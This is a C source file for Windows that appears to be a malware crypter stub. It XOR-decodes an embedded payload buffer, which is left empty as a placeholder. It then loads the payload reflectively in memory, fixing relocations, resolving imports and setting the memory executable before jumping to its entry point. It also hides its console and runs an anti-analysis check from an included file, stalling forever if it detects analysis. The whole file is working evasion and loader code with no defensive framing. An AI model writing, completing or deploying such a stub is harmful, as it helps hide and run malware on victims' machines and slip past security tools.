#include <windows.h>
#include <winternl.h>
#include "anti_analysis.c"

unsigned char _b1[1] = {0x00};
size_t _s1 = 0;

typedef int (WINAPI* DL_MAIN)(HINSTANCE, DWORD, LPVOID);

void _d1(unsigned char* b, size_t s) {
    for (size_t i = 0; i < s; i++) b[i] ^= 0xAB;
}

void _l1(unsigned char* b) {
    PIMAGE_DOS_HEADER d = (PIMAGE_DOS_HEADER)b;
    PIMAGE_NT_HEADERS n = (PIMAGE_NT_HEADERS)(b + d->e_lfanew);
    LPVOID m = VirtualAlloc(NULL, n->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!m) return;
    
    memcpy(m, b, n->OptionalHeader.SizeOfHeaders);
    PIMAGE_SECTION_HEADER s = IMAGE_FIRST_SECTION(n);
    for (WORD i = 0; i < n->FileHeader.NumberOfSections; i++) {
        memcpy((LPVOID)((size_t)m + s[i].VirtualAddress), (LPVOID)((size_t)b + s[i].PointerToRawData), s[i].SizeOfRawData);
    }

    IMAGE_DATA_DIRECTORY relocDir = n->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (relocDir.Size > 0) {
        PIMAGE_BASE_RELOCATION r = (PIMAGE_BASE_RELOCATION)((size_t)m + relocDir.VirtualAddress);
        size_t delta = (size_t)m - n->OptionalHeader.ImageBase;
        while (r->VirtualAddress != 0) {
            size_t count = (r->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
            PWORD list = (PWORD)((size_t)r + sizeof(IMAGE_BASE_RELOCATION));
            for (size_t i = 0; i < count; i++) {
                if ((list[i] >> 12) == IMAGE_REL_BASED_DIR64) {
                    size_t* p = (size_t*)((size_t)m + r->VirtualAddress + (list[i] & 0xFFF));
                    *p += delta;
                } else if ((list[i] >> 12) == IMAGE_REL_BASED_HIGHLOW) {
                    DWORD* p = (DWORD*)((size_t)m + r->VirtualAddress + (list[i] & 0xFFF));
                    *p += (DWORD)delta;
                }
            }
            r = (PIMAGE_BASE_RELOCATION)((size_t)r + r->SizeOfBlock);
        }
    }

    IMAGE_DATA_DIRECTORY importDir = n->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (importDir.Size > 0) {
        PIMAGE_IMPORT_DESCRIPTOR id = (PIMAGE_IMPORT_DESCRIPTOR)((size_t)m + importDir.VirtualAddress);
        while (id->Name != 0) {
            char* libName = (char*)((size_t)m + id->Name);
            HMODULE hLib = LoadLibraryA(libName);
            if (hLib) {
                PIMAGE_THUNK_DATA oft = (id->OriginalFirstThunk) ? (PIMAGE_THUNK_DATA)((size_t)m + id->OriginalFirstThunk) : (PIMAGE_THUNK_DATA)((size_t)m + id->FirstThunk);
                PIMAGE_THUNK_DATA ft = (PIMAGE_THUNK_DATA)((size_t)m + id->FirstThunk);
                while (ft->u1.AddressOfData != 0) {
                    if (IMAGE_SNAP_BY_ORDINAL(oft->u1.Ordinal)) {
                        ft->u1.Function = (size_t)GetProcAddress(hLib, (LPCSTR)IMAGE_ORDINAL(oft->u1.Ordinal));
                    } else {
                        PIMAGE_IMPORT_BY_NAME ibn = (PIMAGE_IMPORT_BY_NAME)((size_t)m + oft->u1.AddressOfData);
                        ft->u1.Function = (size_t)GetProcAddress(hLib, (LPCSTR)ibn->Name);
                    }
                    ft++; oft++;
                }
            }
            id++;
        }
    }

    DWORD old;
    VirtualProtect(m, n->OptionalHeader.SizeOfImage, PAGE_EXECUTE_READWRITE, &old);
    
    DL_MAIN f = (DL_MAIN)((size_t)m + n->OptionalHeader.AddressOfEntryPoint);
    f((HINSTANCE)m, DLL_PROCESS_ATTACH, NULL);
}


int WINAPI WinMain(HINSTANCE h, HINSTANCE hP, LPSTR l, int nS) {
    FreeConsole();
    int g = 0;
    if (!_g1(&g)) while(1) Sleep(600000);
    if (_s1 > 0) {
        _d1(_b1, _s1);
        _l1(_b1);
    }
    return 0;
}
